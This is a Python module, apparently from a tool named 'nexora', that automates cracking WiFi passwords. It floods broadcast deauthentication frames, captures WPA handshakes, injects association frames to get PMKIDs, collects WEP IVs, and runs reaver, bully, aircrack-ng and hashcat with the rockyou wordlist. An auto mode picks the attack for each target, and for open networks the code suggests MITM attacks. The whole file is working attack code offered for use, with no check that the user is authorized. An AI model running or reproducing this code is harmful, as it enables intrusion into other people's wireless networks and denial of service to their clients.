"""
Automated WiFi password extraction engine.
Orchestrates: deauth → EAPOL capture → handshake file → aircrack-ng
              PMKID capture → hash file → hashcat/aircrack-ng
              WEP IVs → cap file → aircrack-ng
              WPS → reaver/bully PIN brute-force
"""

import os
import uuid
import threading
import time
import datetime
import subprocess
import tempfile

try:
    from scapy.all import (
        RadioTap, Dot11, Dot11Beacon, Dot11Deauth, Dot11Auth,
        Dot11AssoReq, Dot11AssoResp, Dot11Elt, EAPOL,
        sendp, AsyncSniffer, conf as scapy_conf, RandMAC
    )
    scapy_conf.verb = 0
    SCAPY_AVAILABLE = True
except ImportError:
    SCAPY_AVAILABLE = False

import data.store as store

# Persist crack jobs across API calls
crack_jobs: dict[str, dict] = {}

CAPTURE_DIR = "/tmp/nexora_captures"
os.makedirs(CAPTURE_DIR, exist_ok=True)

DEFAULT_WORDLISTS = [
    "/usr/share/wordlists/rockyou.txt",
    "/usr/share/wordlists/fasttrack.txt",
    "/usr/share/wordlists/metasploit/unix_passwords.txt",
    "/usr/share/john/password.lst",
    "/usr/share/wordlists/nmap.lst",
]

_crack_stop_events: dict[str, threading.Event] = {}


def _now_iso():
    return datetime.datetime.utcnow().isoformat() + "Z"


def _find_wordlist(user_path: str | None = None) -> str | None:
    if user_path and os.path.exists(user_path):
        return user_path
    for wl in DEFAULT_WORDLISTS:
        if os.path.exists(wl):
            return wl
    return None


def _tool_exists(tool: str) -> bool:
    try:
        result = subprocess.run(
            ["which", tool], capture_output=True, text=True, timeout=3
        )
        return result.returncode == 0
    except Exception:
        return False


def _emit(job: dict, line: str, socketio=None):
    job["output"].append(line)
    if socketio:
        socketio.emit("crack_output", {"jobId": job["id"], "line": line})


def _set_channel(iface: str, channel: int, output_fn):
    try:
        result = subprocess.run(
            ["iw", "dev", iface, "set", "channel", str(channel)],
            capture_output=True, text=True, timeout=5
        )
        if result.returncode == 0:
            output_fn(f"[*] Channel set to {channel}")
            return True
    except Exception:
        pass
    try:
        subprocess.run(
            ["iwconfig", iface, "channel", str(channel)],
            capture_output=True, timeout=5
        )
        return True
    except Exception:
        pass
    return False


# ── PMKID Attack + Crack ──────────────────────────────────────────────────────

def _run_pmkid_crack(job: dict, bssid: str, ssid: str, channel: int | None,
                     wordlist_path: str | None, iface: str, socketio):
    stop_ev = _crack_stop_events[job["id"]]
    out = lambda l: _emit(job, l, socketio)

    out(f"[*] PMKID Attack on {ssid or bssid}")
    out(f"[*] Interface: {iface}")

    if channel:
        _set_channel(iface, channel, out)
        out(f"[*] Locked to channel {channel}")
    else:
        out(f"[*] Channel hopping active (continuous scan mode)")

    out(f"[*] Sending association request to capture PMKID...")
    our_mac = str(RandMAC())
    found_pmkid = []
    hash_file = os.path.join(CAPTURE_DIR, f"pmkid_{bssid.replace(':', '')}_{int(time.time())}.22000")

    def handle(pkt):
        if found_pmkid:
            return
        if pkt.haslayer(EAPOL) or pkt.haslayer(Dot11AssoResp):
            if pkt.haslayer(Dot11):
                addrs = {(pkt[Dot11].addr1 or "").lower(),
                         (pkt[Dot11].addr2 or "").lower(),
                         (pkt[Dot11].addr3 or "").lower()}
                if bssid.lower() in addrs:
                    raw = bytes(pkt)
                    # Locate RSN IE and extract potential PMKID (last 16 bytes of RSN PMKID list)
                    for i in range(len(raw) - 20):
                        if raw[i] == 0x30 and i + 20 < len(raw):
                            pmkid_candidate = raw[i + 4:i + 20].hex()
                            if pmkid_candidate != "0" * 32:
                                found_pmkid.append(pmkid_candidate)
                                out(f"[!] PMKID candidate captured: {pmkid_candidate}")
                                break

    # Send auth + assoc to trigger PMKID in response
    auth_pkt = (RadioTap() /
                Dot11(addr1=bssid, addr2=our_mac, addr3=bssid) /
                Dot11Auth(algo=0, seqnum=1, status=0))
    assoc_pkt = (RadioTap() /
                 Dot11(addr1=bssid, addr2=our_mac, addr3=bssid) /
                 Dot11AssoReq(cap=0x0411, listen_interval=10) /
                 Dot11Elt(ID="SSID", info=ssid or "") /
                 Dot11Elt(ID="Rates", info=b"\x82\x84\x8b\x96\x24\x30\x48\x6c") /
                 # RSN IE for WPA2
                 Dot11Elt(ID=48, info=bytes.fromhex("0100000fac040100000fac040100000fac020000")))

    try:
        sendp(auth_pkt, iface=iface, count=3, inter=0.1, verbose=False)
        time.sleep(0.3)
        sendp(assoc_pkt, iface=iface, count=3, inter=0.1, verbose=False)
    except PermissionError:
        out("[!] Permission denied — requires root/sudo for frame injection.")
        job["status"] = "failed"
        return

    sniffer = AsyncSniffer(iface=iface, prn=handle, store=False, monitor=True)
    sniffer.start()

    # Also try hcxdumptool if available
    hcx_proc = None
    hcx_file = os.path.join(CAPTURE_DIR, f"hcx_{bssid.replace(':', '')}_{int(time.time())}.pcapng")
    if _tool_exists("hcxdumptool") and channel:
        try:
            bssid_filter = bssid.replace(":", "")
            hcx_proc = subprocess.Popen(
                ["hcxdumptool", "-i", iface, f"--filterlist_ap={bssid_filter}",
                 "--filtermode=2", "-o", hcx_file, "--rds=1"],
                stdout=subprocess.PIPE, stderr=subprocess.PIPE
            )
            out(f"[*] hcxdumptool running for enhanced PMKID capture...")
        except Exception as e:
            out(f"[*] hcxdumptool not available ({e}), using Scapy capture only")

    out(f"[*] Waiting for PMKID (timeout: 30s)...")
    for _ in range(60):
        if stop_ev.is_set() or found_pmkid:
            break
        time.sleep(0.5)

    sniffer.stop()
    if hcx_proc:
        hcx_proc.terminate()
        # Convert to hashcat format if hcxtools available
        if os.path.exists(hcx_file) and _tool_exists("hcxpcapngtool"):
            conv_file = hash_file
            subprocess.run(
                ["hcxpcapngtool", "-o", conv_file, hcx_file],
                capture_output=True, timeout=30
            )
            if os.path.exists(conv_file) and os.path.getsize(conv_file) > 0:
                out(f"[+] hcxtools extracted hash file: {conv_file}")
                found_pmkid.append("hcxtools")

    if not found_pmkid:
        out(f"[!] No PMKID captured. AP may not be responding or WPA3 is in use.")
        out(f"[*] Falling back to handshake capture method...")
        sniffer.stop()
        _run_handshake_crack(job, bssid, ssid, channel, wordlist_path, iface, socketio, _continuing=True)
        return

    # Write PMKID in hashcat 22000 format: PMKID*AP_MAC*STA_MAC*ESSID_HEX
    bssid_hex = bssid.replace(":", "")
    sta_hex = our_mac.replace(":", "")
    ssid_hex = ssid.encode().hex() if ssid else ""
    hash_line = f"{found_pmkid[0]}*{bssid_hex}*{sta_hex}*{ssid_hex}"

    with open(hash_file, "w") as f:
        f.write(hash_line + "\n")
    out(f"[+] Hash saved: {hash_file}")
    job["result"]["hashFile"] = hash_file

    _crack_hash(job, hash_file, bssid, wordlist_path, out, stop_ev, socketio)


# ── Handshake Capture + Crack ─────────────────────────────────────────────────

def _run_handshake_crack(job: dict, bssid: str, ssid: str, channel: int | None,
                         wordlist_path: str | None, iface: str, socketio,
                         _continuing=False):
    stop_ev = _crack_stop_events[job["id"]]
    out = lambda l: _emit(job, l, socketio)

    if not _continuing:
        out(f"[*] Handshake Capture + Crack on {ssid or bssid}")
        out(f"[*] Interface: {iface}")
        if channel:
            _set_channel(iface, channel, out)
        else:
            out(f"[*] Channel hopping active")

    cap_file = os.path.join(CAPTURE_DIR, f"handshake_{bssid.replace(':', '')}_{int(time.time())}.cap")
    eapol_frames = []

    def handle(pkt):
        if pkt.haslayer(EAPOL):
            if pkt.haslayer(Dot11):
                addrs = {(pkt[Dot11].addr1 or "").lower(),
                         (pkt[Dot11].addr2 or "").lower(),
                         (pkt[Dot11].addr3 or "").lower()}
                if bssid.lower() in addrs:
                    eapol_frames.append(pkt)
                    msg_num = len(eapol_frames)
                    out(f"[!] EAPOL Message {msg_num}/4 captured")

    # Send deauth to force reauthentication
    out(f"[*] Sending deauth to force re-authentication...")
    try:
        deauth_pkt = (RadioTap() /
                      Dot11(addr1="ff:ff:ff:ff:ff:ff", addr2=bssid, addr3=bssid) /
                      Dot11Deauth(reason=7))
        sendp(deauth_pkt, iface=iface, count=5, inter=0.1, verbose=False)
    except PermissionError:
        out("[!] Permission denied — requires root/sudo.")
        job["status"] = "failed"
        return

    sniffer = AsyncSniffer(iface=iface, prn=handle, store=False, monitor=True)
    sniffer.start()

    # Keep deauthing every 10s until we get handshake or timeout
    out(f"[*] Listening for WPA handshake (up to 120s)...")
    timeout = 120
    start_t = time.time()
    last_deauth = start_t

    while time.time() - start_t < timeout and not stop_ev.is_set():
        if len(eapol_frames) >= 2:
            break
        # Re-deauth every 10s
        if time.time() - last_deauth > 10:
            try:
                sendp(deauth_pkt, iface=iface, count=3, inter=0.1, verbose=False)
                out(f"[*] Re-sending deauth (elapsed: {int(time.time() - start_t)}s, EAPOL msgs: {len(eapol_frames)}/4)")
                last_deauth = time.time()
            except Exception:
                pass
        time.sleep(1)

    sniffer.stop()

    if len(eapol_frames) < 2:
        out(f"[!] Only {len(eapol_frames)}/4 EAPOL messages captured. Handshake incomplete.")
        out(f"[!] Tips: ensure client is connected and in range, or try a specific client MAC.")
        job["status"] = "failed"
        return

    out(f"[+] Captured {len(eapol_frames)} EAPOL frames — handshake complete!")

    # Write capture file using Scapy's wrpcap
    try:
        from scapy.all import wrpcap
        wrpcap(cap_file, eapol_frames)
        out(f"[+] Capture saved: {cap_file}")
        job["result"]["capFile"] = cap_file
    except Exception as e:
        out(f"[!] Could not save capture: {e}")
        job["status"] = "failed"
        return

    _crack_with_aircrack(job, cap_file, bssid, wordlist_path, out, stop_ev, socketio)


# ── WEP Crack ─────────────────────────────────────────────────────────────────

def _run_wep_crack(job: dict, bssid: str, ssid: str, channel: int | None,
                   iface: str, socketio):
    stop_ev = _crack_stop_events[job["id"]]
    out = lambda l: _emit(job, l, socketio)

    out(f"[*] WEP IV Collection + Crack on {ssid or bssid}")
    if channel:
        _set_channel(iface, channel, out)

    cap_file = os.path.join(CAPTURE_DIR, f"wep_{bssid.replace(':', '')}_{int(time.time())}.cap")

    # Collect WEP IVs
    ivs = []

    def handle(pkt):
        if pkt.haslayer(Dot11):
            if pkt[Dot11].FCfield & 0x40:  # WEP encrypted
                addrs = {(pkt[Dot11].addr1 or "").lower(),
                         (pkt[Dot11].addr2 or "").lower(),
                         (pkt[Dot11].addr3 or "").lower()}
                if bssid.lower() in addrs:
                    ivs.append(pkt)

    sniffer = AsyncSniffer(iface=iface, prn=handle, store=False, monitor=True)
    sniffer.start()

    out(f"[*] Collecting WEP IVs (need ~5000+ for cracking)...")
    start_t = time.time()
    last_log = start_t
    while not stop_ev.is_set():
        if time.time() - last_log > 5:
            out(f"[*] {len(ivs)} IVs collected...")
            last_log = time.time()
        if len(ivs) >= 20000:
            break
        if time.time() - start_t > 300:
            out(f"[*] Timeout reached with {len(ivs)} IVs")
            break
        time.sleep(1)

    sniffer.stop()

    if len(ivs) < 5000:
        out(f"[!] Only {len(ivs)} IVs — need more traffic. Try again when the network has active clients.")
        job["status"] = "failed"
        return

    out(f"[+] Collected {len(ivs)} IVs — running aircrack-ng...")
    try:
        from scapy.all import wrpcap
        wrpcap(cap_file, ivs)
        job["result"]["capFile"] = cap_file
    except Exception as e:
        out(f"[!] Could not save IVs: {e}")
        job["status"] = "failed"
        return

    if _tool_exists("aircrack-ng"):
        try:
            proc = subprocess.Popen(
                ["aircrack-ng", "-b", bssid, cap_file],
                stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                text=True, bufsize=1
            )
            for line in proc.stdout:
                line = line.rstrip()
                if line:
                    out(f"    {line}")
                    if "KEY FOUND" in line.upper():
                        import re
                        m = re.search(r'\[\s*(.+?)\s*\]', line)
                        if m:
                            password = m.group(1)
                            job["result"]["found"] = True
                            job["result"]["password"] = password
                            out(f"[!!!] WEP KEY FOUND: {password}")
                if stop_ev.is_set():
                    proc.terminate()
                    break
            proc.wait()
        except Exception as e:
            out(f"[!] aircrack-ng error: {e}")
    else:
        out(f"[!] aircrack-ng not found. Install: sudo apt install aircrack-ng")
        out(f"[*] Capture saved to {cap_file} — crack manually with: aircrack-ng -b {bssid} {cap_file}")


# ── WPS Crack ─────────────────────────────────────────────────────────────────

def _run_wps_crack(job: dict, bssid: str, ssid: str, channel: int | None,
                   iface: str, socketio):
    stop_ev = _crack_stop_events[job["id"]]
    out = lambda l: _emit(job, l, socketio)

    out(f"[*] WPS PIN Attack on {ssid or bssid}")
    if channel:
        _set_channel(iface, channel, out)
        ch_str = str(channel)
    else:
        # Try to determine channel from scan data
        with store.lock():
            net = store.networks.get(bssid.lower(), {})
        ch_str = str(net.get("channel", 6))
        out(f"[*] Using channel {ch_str} from scan data")

    # Try Pixie Dust first (faster), then PIN brute-force
    if _tool_exists("reaver"):
        out(f"[*] Trying Pixie Dust attack first (reaver --pixie-dust)...")
        try:
            proc = subprocess.Popen(
                ["reaver", "-i", iface, "-b", bssid, "-c", ch_str,
                 "--pixie-dust", "-vv", "--no-nacks"],
                stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                text=True, bufsize=1
            )
            out(f"[*] reaver running (Pixie Dust mode)...")
            for line in proc.stdout:
                line = line.rstrip()
                if line and any(kw in line.lower() for kw in ["wps pin", "wpa psk", "pin:", "found", "pixie"]):
                    out(f"    {line}")
                    if "wpa psk" in line.lower() or "password" in line.lower():
                        import re
                        m = re.search(r"['\"](.+?)['\"]", line)
                        if m:
                            job["result"]["found"] = True
                            job["result"]["password"] = m.group(1)
                            out(f"[!!!] WPS PIN CRACKED! Password: {m.group(1)}")
                if stop_ev.is_set():
                    proc.terminate()
                    break
            proc.wait(timeout=120)
        except subprocess.TimeoutExpired:
            proc.terminate()
            out(f"[*] Pixie Dust timed out — AP may not be vulnerable")
        except Exception as e:
            out(f"[!] reaver error: {e}")
    elif _tool_exists("bully"):
        out(f"[*] Trying Pixie Dust via bully...")
        try:
            proc = subprocess.Popen(
                ["bully", iface, "-b", bssid, "-c", ch_str, "-d"],
                stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                text=True, bufsize=1
            )
            for line in proc.stdout:
                line = line.rstrip()
                if line:
                    out(f"    {line}")
                    if "key" in line.lower() or "psk" in line.lower():
                        job["result"]["found"] = True
                        import re
                        m = re.search(r"['\"](.+?)['\"]", line)
                        if m:
                            job["result"]["password"] = m.group(1)
                if stop_ev.is_set():
                    proc.terminate()
                    break
            proc.wait(timeout=120)
        except Exception as e:
            out(f"[!] bully error: {e}")
    else:
        out(f"[!] Neither reaver nor bully found. Install: sudo apt install reaver")
        out(f"[*] Manual: sudo reaver -i {iface} -b {bssid} -c {ch_str} --pixie-dust -vv")


# ── Hash Cracking via aircrack-ng / hashcat ───────────────────────────────────

def _crack_with_aircrack(job: dict, cap_file: str, bssid: str,
                          wordlist_path: str | None, out, stop_ev, socketio):
    wl = _find_wordlist(wordlist_path)
    if not wl:
        out(f"[!] No wordlist found.")
        out(f"[*] Common paths: {', '.join(DEFAULT_WORDLISTS[:2])}")
        out(f"[*] Download rockyou: sudo gzip -d /usr/share/wordlists/rockyou.txt.gz")
        out(f"[*] Capture saved to {cap_file} — crack manually:")
        out(f"    aircrack-ng -w /path/to/wordlist.txt -b {bssid} {cap_file}")
        job["status"] = "completed"
        return

    out(f"[*] Wordlist: {wl}")

    if _tool_exists("aircrack-ng"):
        out(f"[*] Running aircrack-ng...")
        try:
            proc = subprocess.Popen(
                ["aircrack-ng", "-w", wl, "-b", bssid, cap_file],
                stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                text=True, bufsize=1
            )
            for line in proc.stdout:
                line = line.rstrip()
                if line:
                    out(f"    {line}")
                    line_upper = line.upper()
                    if "KEY FOUND" in line_upper:
                        import re
                        m = re.search(r'KEY FOUND.*?\[\s*(.+?)\s*\]', line, re.IGNORECASE)
                        if m:
                            password = m.group(1)
                            job["result"]["found"] = True
                            job["result"]["password"] = password
                            out(f"[!!!] PASSWORD FOUND: {password}")
                    elif "FAILED" in line_upper or "NOT IN DICTIONARY" in line_upper:
                        out(f"[!] Password not in wordlist. Try a larger wordlist.")
                if stop_ev.is_set():
                    proc.terminate()
                    break
            proc.wait()
        except Exception as e:
            out(f"[!] aircrack-ng error: {e}")
    else:
        out(f"[!] aircrack-ng not found. Install: sudo apt install aircrack-ng")
        out(f"[*] Manual: aircrack-ng -w {wl} -b {bssid} {cap_file}")

    job["status"] = "completed"


def _crack_hash(job: dict, hash_file: str, bssid: str,
                wordlist_path: str | None, out, stop_ev, socketio):
    wl = _find_wordlist(wordlist_path)
    if not wl:
        out(f"[!] No wordlist found. Paths tried: {', '.join(DEFAULT_WORDLISTS[:2])}")
        out(f"[*] Hash saved to {hash_file} — crack manually:")
        out(f"    hashcat -m 22000 {hash_file} /path/to/wordlist.txt")
        out(f"    aircrack-ng -w /path/to/wordlist.txt {hash_file}")
        job["status"] = "completed"
        return

    out(f"[*] Cracking with wordlist: {wl}")

    # Try hashcat first (GPU-accelerated)
    if _tool_exists("hashcat"):
        out(f"[*] Running hashcat (mode 22000)...")
        try:
            proc = subprocess.Popen(
                ["hashcat", "-m", "22000", hash_file, wl, "--force",
                 "--status", "--status-timer=5", "--quiet"],
                stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                text=True, bufsize=1
            )
            for line in proc.stdout:
                line = line.rstrip()
                if line:
                    out(f"    {line}")
                    if ":" in line and not line.startswith("[") and not line.startswith("Session"):
                        parts = line.split(":")
                        if len(parts) > 1:
                            password = parts[-1].strip()
                            job["result"]["found"] = True
                            job["result"]["password"] = password
                            out(f"[!!!] PASSWORD FOUND (hashcat): {password}")
                if stop_ev.is_set():
                    proc.terminate()
                    break
            proc.wait()
        except Exception as e:
            out(f"[!] hashcat error: {e}")
    elif _tool_exists("aircrack-ng"):
        out(f"[*] Running aircrack-ng on PMKID hash...")
        try:
            proc = subprocess.Popen(
                ["aircrack-ng", "-w", wl, hash_file],
                stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                text=True, bufsize=1
            )
            for line in proc.stdout:
                line = line.rstrip()
                if line:
                    out(f"    {line}")
                    if "KEY FOUND" in line.upper():
                        import re
                        m = re.search(r'KEY FOUND.*?\[\s*(.+?)\s*\]', line, re.IGNORECASE)
                        if m:
                            password = m.group(1)
                            job["result"]["found"] = True
                            job["result"]["password"] = password
                            out(f"[!!!] PASSWORD FOUND: {password}")
                if stop_ev.is_set():
                    proc.terminate()
                    break
            proc.wait()
        except Exception as e:
            out(f"[!] aircrack-ng error: {e}")
    else:
        out(f"[!] No cracking tool found. Install: sudo apt install aircrack-ng hashcat")
        out(f"[*] Hash saved: {hash_file}")
        out(f"[*] Manual: hashcat -m 22000 {hash_file} {wl}")

    job["status"] = "completed"


# ── Auto Method Selection ─────────────────────────────────────────────────────

def _auto_crack(job: dict, bssid: str, ssid: str, encryption: str,
                wps_enabled: bool, channel: int | None,
                wordlist_path: str | None, iface: str, socketio):
    stop_ev = _crack_stop_events[job["id"]]
    out = lambda l: _emit(job, l, socketio)

    out(f"[*] Auto-crack mode: analyzing target...")
    out(f"[*] SSID: {ssid or '<hidden>'} | BSSID: {bssid}")
    out(f"[*] Encryption: {encryption} | WPS: {'YES' if wps_enabled else 'NO'}")

    enc_upper = encryption.upper()

    if enc_upper == "OPEN":
        out(f"[!] Network is OPEN — no password to crack.")
        out(f"[+] You can directly connect and perform MITM attacks.")
        job["status"] = "completed"
        return

    if enc_upper == "WEP":
        out(f"[*] WEP detected — using IV collection + aircrack-ng")
        _run_wep_crack(job, bssid, ssid, channel, iface, socketio)
        return

    # WPA/WPA2/WPA3 — try PMKID first (no client needed)
    if enc_upper not in ("WPA3",):
        out(f"[*] Trying PMKID attack first (fastest, no client required)...")
        _run_pmkid_crack(job, bssid, ssid, channel, wordlist_path, iface, socketio)
        if job["result"].get("found"):
            return

    # If PMKID failed and WPS is enabled, try WPS attack
    if wps_enabled and not stop_ev.is_set():
        out(f"[*] WPS enabled — trying Pixie Dust / PIN attack...")
        _run_wps_crack(job, bssid, ssid, channel, iface, socketio)
        if job["result"].get("found"):
            return

    # Last resort: deauth + handshake capture
    if not stop_ev.is_set() and not job["result"].get("found"):
        out(f"[*] Falling back to deauth + handshake capture...")
        _run_handshake_crack(job, bssid, ssid, channel, wordlist_path, iface, socketio, _continuing=True)


# ── Public API ─────────────────────────────────────────────────────────────────

def start_crack_job(bssid: str, ssid: str, method: str, channel: int | None,
                    wordlist: str | None, socketio) -> dict:
    if not SCAPY_AVAILABLE:
        return {"error": "Scapy not available"}

    iface = store.scan_adapter_id or "wlan0"

    job_id = str(uuid.uuid4())
    job = {
        "id": job_id,
        "bssid": bssid,
        "ssid": ssid,
        "method": method,
        "channel": channel,
        "wordlist": wordlist or _find_wordlist(),
        "iface": iface,
        "status": "running",
        "startedAt": _now_iso(),
        "stoppedAt": None,
        "output": [],
        "result": {
            "found": False,
            "password": None,
            "hashFile": None,
            "capFile": None,
        },
    }
    crack_jobs[job_id] = job

    stop_ev = threading.Event()
    _crack_stop_events[job_id] = stop_ev

    # Get network metadata from store
    with store.lock():
        net = store.networks.get(bssid.lower(), {})
    encryption = net.get("encryption", "WPA2")
    wps_enabled = net.get("wpsEnabled", False)
    if not ssid:
        ssid = net.get("ssid", "")

    def run():
        try:
            if method == "auto":
                _auto_crack(job, bssid, ssid, encryption, wps_enabled,
                            channel, wordlist, iface, socketio)
            elif method == "pmkid":
                _run_pmkid_crack(job, bssid, ssid, channel, wordlist, iface, socketio)
            elif method == "handshake":
                _run_handshake_crack(job, bssid, ssid, channel, wordlist, iface, socketio)
            elif method == "wep":
                _run_wep_crack(job, bssid, ssid, channel, iface, socketio)
            elif method == "wps":
                _run_wps_crack(job, bssid, ssid, channel, iface, socketio)
            else:
                _auto_crack(job, bssid, ssid, encryption, wps_enabled,
                            channel, wordlist, iface, socketio)
        except Exception as e:
            job["output"].append(f"[!] Fatal error: {e}")
            job["status"] = "failed"
        finally:
            if job["status"] == "running":
                job["status"] = "completed"
            job["stoppedAt"] = _now_iso()
            if socketio:
                socketio.emit("crack_complete", {
                    "jobId": job_id,
                    "status": job["status"],
                    "found": job["result"]["found"],
                    "password": job["result"]["password"],
                })

    t = threading.Thread(target=run, daemon=True)
    t.start()
    return job


def stop_crack_job(job_id: str) -> dict | None:
    job = crack_jobs.get(job_id)
    if not job:
        return None
    stop_ev = _crack_stop_events.get(job_id)
    if stop_ev:
        stop_ev.set()
    job["status"] = "stopped"
    job["stoppedAt"] = _now_iso()
    job["output"].append("[*] Crack job stopped by user.")
    return job


def list_crack_jobs() -> list[dict]:
    return list(crack_jobs.values())


def get_crack_job(job_id: str) -> dict | None:
    return crack_jobs.get(job_id)
